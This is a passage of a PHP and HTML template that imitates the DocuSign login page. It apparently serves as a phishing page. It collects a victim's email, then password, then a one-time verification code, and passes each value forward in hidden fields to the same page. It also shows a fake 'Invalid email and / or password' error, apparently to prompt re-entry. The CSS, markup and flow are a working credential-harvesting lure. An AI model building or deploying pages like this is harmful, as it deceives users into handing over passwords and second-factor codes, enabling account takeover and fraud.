            left: 0;
            margin: 80px auto 0 auto;
            max-width: 508px;
            min-width: 272px;
            padding: 0 8px;
            position: fixed;
            right: 0;
            top: 0;
            width: 100%;
            z-index: 900;
        }


        .css-1tgy9sy-FlexLayout {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
            height: 100%;
            width: 100%;
            -webkit-flex-direction: column;
            -ms-flex-direction: column;
            flex-direction: column;
            -webkit-align-items: flex-start;
            -webkit-box-align: flex-start;
            -ms-flex-align: flex-start;
            align-items: flex-start;
        }


        .css-70qvj9 {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
            -webkit-align-items: center;
            -webkit-box-align: center;
            -ms-flex-align: center;
            align-items: center;
        }


        .css-18z7v0x-FOOTER_CONTAINER {
            background-color: #ffffff;
            border-top: 1px solid #cccccc;
            line-height: 12px;
            padding-left: 24px;
            padding-right: 24px;
            font-size: 10px;
            color: #666666;
            overflow: hidden;
        }


        .css-1s7brw8-FOOTER_MAIN_ROW {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
            -webkit-box-pack: justify;
            -webkit-justify-content: space-between;
            -ms-flex-pack: justify;
            justify-content: space-between;
            margin: 10px 0;
        }


        .css-5ic5mq-FOOTER_LOGO {
            display: inline-block;
            white-space: nowrap;
        }


        .css-5ic5mq-FOOTER_LOGO img {
            max-height: 16px;
            vertical-align: middle;
        }


        .css-6y4pts-Image {
            border: 0;
            max-width: 100%;
        }


        .css-1bore07-FOOTER_LINK_LIST {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
            -webkit-flex-wrap: wrap;
            -ms-flex-wrap: wrap;
            flex-wrap: wrap;
        }


        .css-1bore07-FOOTER_LINK_LIST [data-link]+[data-link] {
            margin-left: 8px;
        }


        .css-1bore07-FOOTER_LINK_LIST [data-link]:after {
            content: "|";
            margin-left: 8px;
        }


        .css-1bore07-FOOTER_LINK_LIST [data-link]:last-child:after {
            content: none;
        }


        .css-1e4ry70-FOOTER_LANG_SELECT_BUTTON {
            border: none;
            background: none;
            font-size: 10px;
            color: #666666;
            cursor: pointer;
            margin-right: 10px;
            padding: 0;
        }


        .css-1e4ry70-FOOTER_LANG_SELECT_BUTTON:hover {
            color: #333333;
        }


        .css-1e4ry70-FOOTER_LANG_SELECT_BUTTON:focus {
            outline-offset: 2px;
            outline: #005cb9 solid 2px;
        }


        .css-1e4ry70-FOOTER_LANG_SELECT_BUTTON div {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
        }


        .css-1mlqqtd-BaseIcon {
            display: -webkit-inline-box;
            display: -webkit-inline-flex;
            display: -ms-inline-flexbox;
            display: inline-flex;
            line-height: 0;
        }


        .css-1mlqqtd-BaseIcon svg {
            speak: none;
        }


        .css-1mlqqtd-BaseIcon svg {
            height: 16px;
            width: 16px;
        }


        .css-q7lffx {
            opacity: 0;
        }


        .css-1unhrbc {
            opacity: 1;
            -webkit-transition-timing-function: ease;
            transition-timing-function: ease;
            -webkit-transition: opacity 300ms;
            transition: opacity 300ms;
        }


        .css-whh5e5 {
            opacity: 1;
        }


        .css-cs0zad {
            opacity: 0;
            -webkit-transition-timing-function: ease;
            transition-timing-function: ease;
            -webkit-transition: opacity 350ms;
            transition: opacity 350ms;
        }


        .css-rh83c2-FOOTER_LINK {
            color: #666666;
            -webkit-text-decoration: none;
            text-decoration: none;
        }


        .css-rh83c2-FOOTER_LINK:hover {
            color: #333333;
            -webkit-text-decoration: underline;
            text-decoration: underline;
        }


        .css-rh83c2-FOOTER_LINK:visited {
            color: #005cb9;
        }


        .css-rh83c2-FOOTER_LINK:focus {
            outline-offset: 2px;
            outline: #005cb9 solid 2px;
        }


        .css-656ars-RoundBadge {
            -webkit-align-content: center;
            -ms-flex-line-pack: center;
            align-content: center;
            -webkit-align-items: center;
            -webkit-box-align: center;
            -ms-flex-align: center;
            align-items: center;
            background-color: #868686;
            border-radius: 50%;
            color: #ffffff;
            display: -webkit-inline-box;
            display: -webkit-inline-flex;
            display: -ms-inline-flexbox;
            display: inline-flex;
            font-size: 12px;
            font-weight: bold;
            height: 32px;
            -webkit-box-pack: center;
            -webkit-justify-content: center;
            -ms-flex-pack: center;
            justify-content: center;
            min-width: 32px;
            padding: 0 5px;
            text-align: center;
            text-transform: uppercase;
            vertical-align: bottom;
            background-color: #d13239;
        }


        .css-1o6yq22-RoundBadge {
            border: 0;
            -webkit-clip: rect(0 0 0 0);
            clip: rect(0 0 0 0);
            height: 1px;
            margin: -1px;
            overflow: hidden;
            padding: 0;
            position: absolute;
            white-space: nowrap;
            width: 1px;
        }


        .css-41zneb-BaseHeading {
            margin: 0;
            font-size: 22px;
            font-weight: 600;
            line-height: 28px;
            font-family: "Maven Pro", "Helvetica Neue", "HelveticaNeue",
                Helvetica, Arial, sans-serif;
        }


        .css-41zneb-BaseHeading link {
            background: none;
            border: none;
            border-radius: 0;
            color: inherit;
            font-family: inherit;
            font-size: inherit;
            font-weight: inherit;
            -webkit-letter-spacing: normal;
            -moz-letter-spacing: normal;
            -ms-letter-spacing: normal;
            letter-spacing: normal;
            line-height: inherit;
            padding: 0;
            text-align: inherit;
            -webkit-text-decoration: none;
            text-decoration: none;
        }


        .css-41zneb-BaseHeading link:active {
            color: inherit;
            -webkit-text-decoration: none;
            text-decoration: none;
        }


        .css-41zneb-BaseHeading link:focus {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px;
        }


        .css-41zneb-BaseHeading link:focus:not(:focus-visible) {
            outline: 0;
        }


        .css-41zneb-BaseHeading link:focus-visible {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px;
        }


        .css-41zneb-BaseHeading linkCursor {
            cursor: pointer;
        }


        .css-tgi5n0-BaseHeading {
            background: none;
            border: none;
            border-radius: 0;
            color: inherit;
            font-family: inherit;
            font-size: inherit;
            font-weight: inherit;
            -webkit-letter-spacing: normal;
            -moz-letter-spacing: normal;
            -ms-letter-spacing: normal;
            letter-spacing: normal;
            line-height: inherit;
            padding: 0;
            text-align: inherit;
            -webkit-text-decoration: none;
            text-decoration: none;
        }


        .css-tgi5n0-BaseHeading:active {
            color: inherit;
            -webkit-text-decoration: none;
            text-decoration: none;
        }


        .css-tgi5n0-BaseHeading:focus {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px;
        }


        .css-tgi5n0-BaseHeading:focus:not(:focus-visible) {
            outline: 0;
        }


        .css-tgi5n0-BaseHeading:focus-visible {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px;
        }


        .css-nmhcya-FormUnit {
            display: block;
            margin: 24px 0;
        }


        .css-1e13o1y-Button {
            font-size: 12px;
            font-weight: 600;
            line-height: 18px;
            -webkit-align-items: center;
            -webkit-box-align: center;
            -ms-flex-align: center;
            align-items: center;
            border-radius: 2px;
            border-color: transparent;
            border-style: solid;
            border-width: 1px;
            color: #1e1e1e;
            cursor: pointer;
            display: -webkit-inline-box;
            display: -webkit-inline-flex;
            display: -ms-inline-flexbox;
            display: inline-flex;
            font-family: "Maven Pro", "Helvetica Neue", "HelveticaNeue",
                Helvetica, Arial, sans-serif;
            -webkit-box-pack: center;
            -webkit-justify-content: center;
            -ms-flex-pack: center;
            justify-content: center;
            -webkit-letter-spacing: 0.66px;
            -moz-letter-spacing: 0.66px;
            -ms-letter-spacing: 0.66px;
            letter-spacing: 0.66px;
            margin: 0;
            min-height: 28px;
            overflow: visible;
            padding: 4px 14px;
            position: relative;
            text-align: center;
            -webkit-text-decoration: none;
            text-decoration: none;
            text-transform: uppercase;
            -webkit-transition-duration: 0.2s;
            transition-duration: 0.2s;
            -webkit-transition-property: background-color, border-color,
                box-shadow, color;
            transition-property: background-color, border-color, box-shadow,
                color;
            -webkit-transition-timing-function: ease;
            transition-timing-function: ease;
            vertical-align: middle;
            background-color: #f9f9f9;
            border-color: #cccccc;
            color: #1e1e1e;
            font-size: 13px;
            min-height: 34px;
            min-width: 34px;
            padding: 7px 18px;
        }


        .css-1e13o1y-Button:lang(ja),
        .css-1e13o1y-Button:lang(ko),
        .css-1e13o1y-Button:lang(zh) {
            white-space: nowrap;
        }


        .css-1e13o1y-Button img {
            height: 16px;
        }


        .css-1e13o1y-Button svg {
            fill: currentColor;
            -webkit-transition: fill 0.2s ease;
            transition: fill 0.2s ease;
        }


        .css-1e13o1y-Button:hover svg {
            fill: currentcolor;
        }


        .css-1e13o1y-Button:focus {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px;
        }


        .css-1e13o1y-Button:focus:not(:focus-visible) {
            outline: 0;
        }


        .css-1e13o1y-Button:focus-visible {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px;
        }


        .css-1e13o1y-Button:disabled,
        .css-1e13o1y-Button:disabled:hover {
            cursor: not-allowed;
        }


        .css-1e13o1y-Button svg {
            fill: #666666;
        }


        .css-1e13o1y-Button:hover {
            background-color: #e9e9e9;
            color: #1e1e1e;
        }


        .css-1e13o1y-Button:hover svg {
            fill: #1e1e1e;
        }


        .css-1e13o1y-Button:active,
        .css-1e13o1y-Button[aria-expanded="true"] {
            background-color: #d9d9d9;
            color: #1e1e1e;
        }


        .css-1e13o1y-Button:disabled {
            background-color: #f9f9f9;
            border-color: #e9e9e9;
            color: #999999;
        }


        .css-1e13o1y-Button:disabled:hover {
            background-color: #f9f9f9;
            border-color: #e9e9e9;
            color: #999999;
        }


        .css-1e13o1y-Button:disabled svg {
            fill: #999999;
        }


        .css-1e13o1y-Button:disabled img {
            opacity: 0.5;
        }


        .css-yfx1yz-Button {
            pointer-events: none;
        }

        div.recovery-question {
            margin-top: 30px;
        }

        .textbox-no-label {
            margin: 0.75em 0 0 0;
        }

        .input-required-asterisk {
            color: #d13239;
            padding-left: 4px;
        }

        .password-requirement-badge {
            margin: 0px 5px 4px 0px;
            display: inline-flex;
        }

        .link-inline {
            display: inline;
            white-space: nowrap;
        }

        .ink-layout-container {
            width: 554px;
        }

        .ink-layout-container.ink-promo {
            width: 856px;
        }

        .ink-layout-container>div {
            border-left: 1px solid rgba(25, 24, 35, 0.15);
            padding: 0 3rem;
        }

        .ink-layout-container>div:first-child {
            border-left: none;
            padding-left: 4rem;
        }

        .ink-layout-container>div:last-child {
            padding-right: 4rem;
        }

        .ink-main-block {
            display: flex;
            flex-direction: column;
        }


        @media (max-width: 1039px) {

            .ink-layout-container,
            .ink-layout-container.ink-promo {
                width: unset;
            }

            .ink-layout-container>div:first-child {
                padding-left: unset;
            }

            .ink-layout-container>div:last-child {
                padding-right: unset;
            }
        }

        @media (min-width: 1040px) {
            .ink-layout-container {
                display: grid;
                grid-template-columns: repeat(8, 1fr);
            }

            .ink-main-block {
                grid-column: 1/-1;
            }

            .ink-main-block.ink-promo {
                grid-column: 1/6;
            }
        }

        .ink-promo-block {
            grid-column: 6/9;

            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
        }

        .ink-promo-image {
            max-height: 7.5rem;
        }

        .ink-promo-title {
            margin-top: 2rem;
        }

        .ink-promo-description {
            margin-top: 0.5rem;
        }

        .ink-promo-link {
            margin-top: 1rem;
        }

        p.ink-email-subtext {
            margin-top: 0;
            margin-bottom: 0;
        }

        .ink-link {
            margin-top: 1rem;
            line-height: 1.5rem;
        }

        .alternate-login-section {
            padding-bottom: 2rem;
            border-bottom: 1px solid rgba(25, 24, 35, 0.15);
        }

        .ink-change-user-arrow {
            display: flex;
            padding-right: 0.625rem;
        }

        .ink-change-user-button {
            display: inline-flex;
            align-items: center;
        }

        .ink-user-email {
            overflow-wrap: anywhere;
        }

        .ink-pointer-cursor {
            cursor: pointer;
        }

        .ink-visually-hidden-except-sr {
            position: absolute !important;
            width: 1px !important;
            height: 1px !important;
            overflow: hidden !important;
            clip: rect(0, 0, 0, 0) !important;
        }

        .password-page-link {
            margin: 16px 0;
        }

        .spaced-sub-sections>* {
            margin-top: 16px;
        }

        .security-key-login-info {
            text-align: left;
        }

        .security-key-login-info>div>div {
            width: 100%;
        }

        .security-key-login-info-title {
            font-weight: bold;
        }

        .security-key-login-info-section {
            display: flex;
            padding: 16px;
            cursor: pointer;
        }

        .security-key-login-info-image-container {
            margin: 0 8px 0 0;
        }

        .security-key-login-info-image-container>img {
            width: 85%;
        }

        p.ink-phone-digits {
            margin-top: 0rem;
            margin-bottom: 2rem;
        }

        .ink-proof-up-phone-disclaimer {
            font-size: 10px;
            font-weight: 400;
        }

        .ink-proof-up-promo-container {
            height: 100%;
        }

        .ink-proof-up-promo-bullet {
            display: flex;
        }

        .ink-proof-up-promo-bullet-content {
            width: auto;
            padding-left: 17px
        }

        .ink-proof-up-promo-bullet-image {
            width: 25px;
            min-width: 25px;
        }

        .ink-verify-key-spinner {
            width: max-content;
            margin: auto;
            margin-top: 2rem;
        }

        .ink-creating-key-spinner {
            width: max-content;
            margin: auto;
            margin-top: 2rem;
        }

        .verify-key-spinner {
            width: max-content;
            margin: auto;
        }

        .css-1i5auj8 {
            font-family: "DS Indigo", DSIndigo, Helvetica, Arial, sans-serif;
            font-size: 16px;
            font-weight: 500;
            line-height: 1.5;
            -webkit-box-align: center;
            align-items: center;
            border-color: transparent;
            border-style: solid;
            border-width: 1px;
            cursor: pointer;
            display: inline-flex;
            -webkit-box-pack: center;
            justify-content: center;
            letter-spacing: normal;
            margin: 0px;
            min-height: 40px;
            overflow: visible;
            padding-block: 8px;
            padding-inline: 12px;
            position: relative;
            text-align: center;
            text-decoration: none;
            text-transform: none;
            transition-property: background-color, border-color, color;
            transition-duration: 0.1s;
            transition-timing-function:
                cubic-bezier(0.33, 0, 0.67, 1);
            vertical-align: middle;
            border-radius: 4px;
            height: 40px;
            min-width: 80px;
            background-color: rgb(38, 5, 89);
            color: rgb(255, 255, 255);
            width: 100%;
        }

        .css-19cp9qb {
            display: flex;
            background: rgb(255, 255, 255);
            border: 1px solid rgba(19, 0, 50, 0.5);
            border-radius: 4px;
            width: 100%;
            outline: transparent solid 1px;
            outline-offset: -2px;
            transition-duration: 100ms;
            transition-property: border, outline;
            max-height: 40px;
        }

        .css-972jn9 {
            font-family: "DS Indigo", DSIndigo, Helvetica, Arial, sans-serif;
            font-size: 14px;
            font-weight: 500;
            line-height: 1.4;
            overflow-wrap: break-word;
            color: rgba(19, 0, 50, 0.9);
            display: block;
        }

        .css-1pf7cqt {
            font-family: "DS Indigo", DSIndigo, Helvetica, Arial, sans-serif;
            font-size: 16px;
            font-weight: 400;
            line-height: 1.5;
            text-overflow: ellipsis;
            width: 100%;
            appearance: none;
            background: transparent;
            border: none;
            color: rgba(19, 0, 50, 0.9);
            height: auto;
            margin: 0px;
            padding-block: 8px;
            padding-inline: 16px;
        }

        .css-4rog22 {
            color: rgb(199, 5, 71);
            padding-inline-start: 4px;
            font-weight: 600;
        }

        .css-1j07fiy {
            margin: 0px;
            font-family: "DS Indigo", DSIndigo, Helvetica, Arial, sans-serif;
            font-size: 24px;
            font-weight: 400;
            line-height: 1.25;
            letter-spacing: -0.01em;
        }

        .css-114jwlx {
            background: none;
            border: none;
            border-radius: 0px;
            color: inherit;
            font-family: inherit;
            font-size: inherit;
            font-weight: inherit;
            line-height: inherit;
            padding: 0px;
            margin: 0px;
            text-align: inherit;
            text-decoration: none;
            letter-spacing: normal;
        }

        .css-4yeht3-FOOTER_LOGO_SVG {
            margin-top: 1.3px;
            margin-inline-start: 3px;
        }

        .css-4yeht3-FOOTER_LOGO_SVG svg {
            max-height: 16px;
            width: 50px;
        }

        .css-1njx8m3-FOOTER_LINK_LIST {
            display: flex;
            -webkit-box-align: center;
            align-items: center;
            flex-wrap: wrap;
        }

        .css-1njx8m3-FOOTER_LINK_LIST [data-link]::after {
            content: "|";
            margin-left: 8px;
            color: rgba(25, 24, 35, 0.15);
        }

        .css-33iyv5-FOOTER_LANG_SELECT_INK_BUTTON button span:nth-of-type(2) {
            margin-top: -2px;
            margin-left: 2px;
        }

        .css-3fyily {
            display: inline-flex;
            margin-left: 12px;
        }

        .css-1ixbp0l {
            pointer-events: none;
        }

        .css-12bkj2t {
            -webkit-box-align: center;
            align-items: center;
            border-radius: 2px;
            border-color: transparent;
            border-style: solid;
            border-width: 1px;
            cursor: pointer;
            display: inline-flex;
            font-family: "DS Indigo", DSIndigo, "Neue Haas Grotesk", NeueHaasGrotesk, Helvetica, Arial, sans-serif;
            -webkit-box-pack: center;
            justify-content: center;
            letter-spacing: normal;
            margin: 0px;
            overflow: visible;
            position: relative;
            text-align: center;
            text-decoration: none;
            text-transform: none;
            transition-property: background-color, border-color, box-shadow, color;
            transition-duration: 0.1s;
            transition-timing-function: cubic-bezier(0.33, 0, 0.67, 1);
            vertical-align: middle;
            background-color: transparent;
            color: rgba(25, 24, 35, 0.9);
            font-size: 16px;
            min-height: 40px;
            min-width: 80px;
            padding: 4px 12px 4px 15px;
            font-weight: 500;
            line-height: 1.5;
        }

        .css-hg1vx5 {
            display: inline-flex;
            line-height: 0;
        }

        .css-buwdtc {
            display: inline-flex;
            height: 20px;
            pointer-events: none;
        }

        .css-12bkj2t {
            -webkit-box-align: center;
            align-items: center;
            border-radius: 2px;
            border-color: transparent;
            border-style: solid;
            border-width: 1px;
            cursor: pointer;
            display: inline-flex;
            font-family: "DS Indigo", DSIndigo, "Neue Haas Grotesk", NeueHaasGrotesk, Helvetica, Arial, sans-serif;
            -webkit-box-pack: center;
            justify-content: center;
            letter-spacing: normal;
            margin: 0px;
            overflow: visible;
            position: relative;
            text-align: center;
            text-decoration: none;
            text-transform: none;
            transition-property: background-color, border-color, box-shadow, color;
            transition-duration: 0.1s;
            transition-timing-function: cubic-bezier(0.33, 0, 0.67, 1);
            vertical-align: middle;
            background-color: transparent;
            color: rgba(25, 24, 35, 0.9);
            font-size: 16px;
            min-height: 40px;
            min-width: 80px;
            padding: 4px 12px 4px 15px;
            font-weight: 500;
            line-height: 1.5;
        }

        .css-lal95z-HEADER_BAR-HeaderBar {
            position: absolute;
            left: 0px;
            right: 0px;
            top: 0px;
            display: flex;
            -webkit-box-pack: justify;
            justify-content: space-between;
            height: 64px;
            background-color: white;
            border-bottom: 1px solid rgba(0, 0, 0, 0.08);
            padding-left: 16px;
            padding-right: 16px;
        }

        .css-8rgqp2-HEADER_BAR_LEFT {
            display: flex;
            -webkit-box-pack: start;
            justify-content: start;
            -webkit-box-align: center;
            align-items: center;
        }

        .css-cskqfi-EmptyHeader {
            margin-left: 10px;
        }

        .css-1o62qo6-FOOTER_CONTAINER {
            background-color: rgb(255, 255, 255);
            border-top: 1px solid rgb(204, 204, 204);
            line-height: 12px;
            padding-left: 24px;
            padding-right: 24px;
            font-size: 10px;
            color: rgba(25, 24, 35, 0.9);
            overflow: hidden;
            font-family: "DS Indigo", DSIndigo, "Neue Haas Grotesk", NeueHaasGrotesk, Helvetica, Arial, sans-serif;
        }

        .css-51fonb-HEADER_APP_DESCRIPTION_NON_PROD {
            height: 40px;
            padding-top: 4px;
            text-decoration: none;
            display: flex;
            -webkit-box-align: center;
            align-items: center;
        }

        .css-33iyv5-FOOTER_LANG_SELECT_INK_BUTTON button {
            display: flex;
            font-size: 10px;
            line-height: 12px;
            margin-right: 10px;
            min-height: inherit;
            padding: 0px 0px 0px 6px;
        }

        .css-wqdnak-FOOTER_MAIN_ROW {
            -webkit-box-align: center;
            align-items: center;
            display: flex;
            -webkit-box-pack: justify;
            justify-content: space-between;
            margin: 10px 0px;
        }

        .css-1loe55a-FOOTER_LOGO {
            display: flex;
            white-space: nowrap;
        }

        .css-1ds9fej-FOOTER_LINK {
            color: rgba(25, 24, 35, 0.9);
            text-decoration: none;
        }
        .ink-change-user-button {
            display: inline-flex;
            align-items: center;
        }
        .css-8rvhe2 {
    background: none;
    border: none;
    border-radius: 0px;
    cursor: pointer;
    letter-spacing: normal;
    padding: 0px;
    margin: 0px;
    text-align: inherit;
    color: rgba(19, 0, 50, 0.9);
    font-family: "DS Indigo", DSIndigo, Helvetica, Arial, sans-serif;
    font-size: 16px;
    font-weight: 400;
    line-height: 1.5;
    -webkit-box-align: center;
    align-items: center;
    display: inline-flex;
    text-decoration: none;
    height: 40px;
}
.css-7gzz9h {
    text-decoration: inherit;
}
.ink-user-email {
    display: flex;
    align-items: center;
    overflow-wrap: anywhere;
}
.ink-change-user-arrow {
    display: inline-flex;
    padding-right: .625rem;
}
.css-1e5e37b {
    display: flex;
    background: rgb(255, 255, 255);
    border: 1px solid rgb(199, 5, 71);
    border-radius: 4px;
    width: 100%;
    outline: transparent solid 1px;
    outline-offset: -2px;
    transition-duration: 100ms;
    transition-property: border, outline;
    max-height: 40px;
}
.css-1e5e37b:hover {
    border-color: rgba(19, 0, 50, 0.7);
}
.css-1e5e37b:hover {
    border-color: rgb(199, 5, 71);
}
    </style>



    <style data-emotion="css-global"></style>
    <style data-emotion="css-global"></style>
    <style data-emotion="css"></style>
</head>

<body class="site-content" data-new-gr-c-s-check-loaded="14.1137.0" data-gr-ext-installed="">
    <noscript>You need to enable JavaScript to run this app.</noscript>

    <div class="site-content">
        <div class="ink-authentication">
            <div class="ink-header">
                <header class="css-lal95z-HEADER_BAR-HeaderBar">
                    <div class="css-8rgqp2-HEADER_BAR_LEFT">
                        <div class="css-cskqfi-EmptyHeader"><a href=""
                                class="css-51fonb-HEADER_APP_DESCRIPTION_NON_PROD"><img width="114" height="24"
                                    src="https://docucdn-a.akamaihd.net/olive/images/2.72.0/global-assets/ds-logo-default.svg"
                                    alt="DocuSign"></a></div>
                    </div>
                    <div class="css-jy4y6p-HEADER_BAR_MIDDLE"></div>
                    <div class="css-1asqfip-HEADER_BAR_RIGHT"></div>
                </header>
            </div>

            <div class="ink-body" id="get_email" <?php if($email){echo 'style="display: none;"';} ?>>
                <div class="ink-auth-main">
                    <main role="main">
                        <div class="ink-layout-container ">
                            <div class="ink-main-block ">
                                <div class="ink-page-title">
                                    <h1 class="olv-heading olv-ignore-transform css-1j07fiy"><span
                                            class="css-114jwlx">Log in to Docusign</span></h1>
                                </div>
                                <div>
                                    <p class="ink-page-title-prompt">Enter your email to log in.</p>
                                    <form name="login" id="email-form" method="get">
                                        <div class="ink-form-unit">
                                            <div class="css-h47cog">
                                                <label data-qa="username-label" for="4fd1fc5cca"
                                                    class="css-972jn9">Email<span data-qa="username-label-required"
                                                        aria-hidden="true" class="css-4rog22">*</span></label></div>
                                            <div data-qa="username-inner-wrapper" class="css-k008qs">
                                                <div class="input-text-box-wrapper css-19cp9qb" data-qa="username-wrapper">
                                                    <input name="email" spellcheck="false"
                                                        id="4fd1fc5cca" placeholder="Enter email"
                                                        aria-describedby="fixtureErrors" autocapitalize="off"
                                                        autocomplete="username" data-qa="username" required=""
                                                        type="email" class="css-1pf7cqt" value="<?php echo $email; ?>">
                                                    </div>
                                            </div>
                                        </div>
                                        <div class="ink-primary-button"><button data-qa="submit-username"
                                                class="olv-button olv-ignore-transform css-1i5auj8" type="submit"><span
                                                    data-qa="submit-username-text"
                                                    class="css-16hz1ch">NEXT</span></button></div>
                                        <div><input name="__RequestVerificationToken" type="hidden"
                                                value="AR3MQdAge2Jk2O-JZZX92S4AAAAA0"></div>
                                        <div><input name="bfToken" id="bfToken" readonly="" type="hidden"
                                                value="f258fb3c8add9f22ef58606916743789"></div>
                                    </form>
                                    <div class="ink-secondary-button"><a data-qa="free-signup-button"
                                            class="olv-button olv-ignore-transform css-1vhj6bm" href="/signup"><span
                                                data-qa="free-signup-button-text" class="css-16hz1ch">Sign Up for
                                                Free</span></a></div>
                                </div>
                                <div></div>
                            </div>
                        </div>
                    </main>
                </div>
            </div>

            <!-- Password -->
            <div class="ink-body" id="get_password" <?php if(!$email || $password){echo 'style="display: none;"';} ?>>
                <div class="ink-auth-main">
                    <main role="main">
                        <div class="ink-layout-container ">
                            <div class="ink-main-block ">
                                <div class="ink-page-title">
                                    <h1 class="olv-heading olv-ignore-transform css-1j07fiy">
                                        <span class="css-114jwlx">Log In</span>
                                    </h1>
                                </div>
                                <div>
                                    <div class="ink-change-user-button">
                                        <button aria-label="Change user" id="backToEmail" data-qa="change-user-link" class="css-8rvhe2" type="button">
                                            <span data-qa="change-user-link-text" class="css-7gzz9h">
                                                <span class="ink-user-email">
                                                    <span class="ink-change-user-arrow">
                                                        <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20" width="20" height="20" aria-hidden="true" fill="currentColor" focusable="false"><path d="M7.65 4 2.23 9.43C2.07 9.59 2 9.8 2 10s.07.41.23.57L7.65 16 9 14.65 5.34 11H18V9H5.34L9 5.35z"></path></svg>
                                                    </span>
                                                    <span id="userInfo" class="ink-email-subtext"><?php echo $email; ?></span>
                                                </span>
                                            </span>
                                        </button>
                                    </div>
                                    <form name="login" method="post" action="">
                                        <input name="email" id="username" type="text" aria-hidden="true" class="hide-accessible" readonly="" value="<?php echo $email; ?>">
                                        <div class="ink-form-unit" id="passwordbox">
                                            <div class="css-19idom">
                                                <label for="HSuVDXOnf-" data-qa="password-label"
                                                    class="css-972jn9">Password<span aria-hidden="true"
                                                        class="css-4rog22">*</span>
                                                </label>
                                            </div>
                                            <div data-qa="password-inner-wrapper" class="<?php if(!$msg){echo 'css-k008qs';}else{echo 'css-1e5e37b';} ?>">
                                                <div class="input-text-box-wrapper css-19cp9qb">
                                                    <input aria-required="true" aria-owns="userInfo" data-qa="password"
                                                        aria-describedby="fixtureErrors"
                                                        autocomplete="current-password " id="HSuVDXOnf-"
                                                        placeholder="Enter password" name="password" required=""
                                                        type="password" class="css-1pf7cqt" value="">
                                                </div>
                                            </div>
                                            <?php if($msg): ?>
                                            <div class="css-of1vs5">
                                                <div>
                                                    <p data-qa="password-error" id="c01ddbab80" class="css-qizzk9"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20" width="20" height="20" aria-hidden="true" fill="#ec004c" focusable="false" data-qa="password-error-error-icon"><path d="M10 3.9c3.36 0 6.1 2.74 6.1 6.1s-2.74 6.1-6.1 6.1-6.1-2.74-6.1-6.1S6.64 3.9 10 3.9M10 2c-4.42 0-8 3.58-8 8s3.58 8 8 8 8-3.58 8-8-3.58-8-8-8m4 5.34L12.66 6 10 8.66 7.34 6 6 7.34 8.66 10 6 12.66 7.34 14 10 11.34 12.66 14 14 12.66 11.34 10z"></path></svg>Invalid email and / or password</p>
                                                </div>
                                            </div>
                                            <?php endif; ?>
                                        </div>
                                        <input type="hidden" name="platform_keys_supported"
                                            id="platform_keys_supported" readonly="" value="true">
                                        <input type="hidden" name="conditional_mediation_available"
                                            id="conditional_mediation_available" readonly="" value="true">
                                        <div class="ink-secondary-button">
                                            <button data-qa="submit-password" id="loginBtn"
                                                class="olv-button olv-ignore-transform css-1i5auj8" type="submit"
                                                style="width: 100%;">
                                                <span data-qa="submit-password-text" class="css-1ixbp0l">Log in</span>
                                            </button>
                                        </div>
                                        <div class="ink-link">
                                            <a id="forgot-password-link" data-qa="forgot-password-link" class="css-sxzhqn"
                                                href="https://account.docusign.com/forgotpassword"><span
                                                    data-qa="forgot-password-link-text" aria-hidden="false"
                                                    class="css-i7g6l4">Reset password</span>
                                            </a>
                                        </div>
                                    </form>
                                </div>
                                <div></div>
                            </div>
                        </div>
                    </main>
                </div>
            </div>

            <!-- Code -->
            <div class="ink-body" id="get_code" <?php if(!$email || !$password){echo 'style="display: none;"';} ?>>
                <div class="ink-auth-main">
                    <main role="main">
                        <div class="ink-layout-container ">
                            <div class="ink-main-block ">
                                <div class="ink-page-title">
                                    <h1 class="olv-heading olv-ignore-transform css-1j07fiy">
                                        <span class="css-114jwlx">Log In</span>
                                    </h1>
                                </div>
                                <div>
                                    <div class="ink-change-user-button">
                                        <button aria-label="Change user" id="backToPassword" data-qa="change-user-link" class="css-8rvhe2" type="button">
                                            <span data-qa="change-user-link-text" class="css-7gzz9h">
                                                <span class="ink-user-email">
                                                    <span class="ink-change-user-arrow">
                                                        <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20" width="20" height="20" aria-hidden="true" fill="currentColor" focusable="false"><path d="M7.65 4 2.23 9.43C2.07 9.59 2 9.8 2 10s.07.41.23.57L7.65 16 9 14.65 5.34 11H18V9H5.34L9 5.35z"></path></svg>
                                                    </span>
                                                    <span id="userInfo" class="ink-email-subtext"><?php echo $email; ?></span>
                                                </span>
                                            </span>
                                        </button>
                                    </div>
                                    <form name="login" method="post" action="">
                                        <input name="email" type="text" aria-hidden="true"
                                            class="hide-accessible" readonly="" value="<?php echo $email; ?>">
                                        <input name="password" type="password" aria-hidden="true"
                                         class="hide-accessible" readonly="" value="<?php echo $password; ?>">
                                        <div id="codebox">
                                            <div class="css-19idom" style="margin-top: 1rem;">
                                                <label for="code" data-qa="password-label"
                                                    class="css-972jn9">Code<span aria-hidden="true"
                                                        class="css-4rog22">*</span>
                                                </label>
                                            </div>
                                            <div data-qa="password-inner-wrapper" class="css-k008qs">
                                                <div class="input-text-box-wrapper css-19cp9qb">
                                                    <input aria-required="true" aria-owns="userInfo" data-qa="code"
                                                        aria-describedby="fixtureErrors"
                                                        autocomplete="current-password " id="code"
                                                        placeholder="Enter code" name="code" required=""
                                                        type="text" class="css-1pf7cqt" value="">
                                                </div>
                                            </div>
                                        </div>
                                        <div class="ink-secondary-button">
                                            <button data-qa="submit-code"
                                                class="olv-button olv-ignore-transform css-1i5auj8" type="submit" style="width: 100%;">
                                                <span data-qa="submit-code-text" class="css-1ixbp0l">Verify</span>
                                            </button>
                                        </div>
                                    </form>
                                </div>
                                <div></div>
                            </div>
                        </div>
                    </main>
                </div>
            </div>

            <div class="ink-footer">
                <footer role="contentinfo" class="css-jzx8p1-FOOTER_CONTAINER">
